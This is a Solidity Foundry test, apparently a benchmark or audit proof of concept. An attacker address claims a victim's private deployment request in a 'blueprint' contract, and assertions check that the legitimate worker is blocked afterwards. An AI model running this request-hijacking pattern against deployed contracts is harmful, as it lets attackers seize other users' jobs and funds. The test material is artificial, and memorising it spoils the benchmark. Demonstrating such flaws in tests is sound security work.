// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L05_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant LEGIT_WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xBAD);

    function _createPrivateRequest(bytes32 pid, address user, string memory proposal, string memory url)
        internal
        returns (bytes32 reqId)
    {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(pid, proposal, address(0), url);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);
        _victim(VICTIM);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");

        bytes32 reqA = _createPrivateRequest(projectA, VICTIM, "proposalA", "https://server.example");
        bytes32 reqB = _createPrivateRequest(projectB, VICTIM, "proposalB", "https://server.example");

        bytes4 sel = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

        bytes memory dataB = abi.encodeWithSelector(sel, projectB, reqB);
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataB);
        assertTrue(okBefore, "legit worker should claim request B before attack");

        bytes memory dataA = abi.encodeWithSelector(sel, projectA, reqA);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projectA, reqA);

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataA);
        assertFalse(okAfter, "legit worker should be blocked from claiming request A after attack");
    }
}
